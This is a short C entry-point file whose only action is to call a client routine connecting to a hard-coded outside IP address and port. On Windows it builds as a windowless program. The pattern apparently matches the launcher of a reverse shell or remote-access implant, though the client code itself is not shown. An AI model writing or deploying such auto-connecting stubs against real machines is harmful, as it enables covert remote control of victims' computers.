#include "entrypoint.h"

#ifdef _WIN32
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
#else
int main(int argc, char** argv){
#endif
    return lancer_client("168.138.65.240", "6969");
}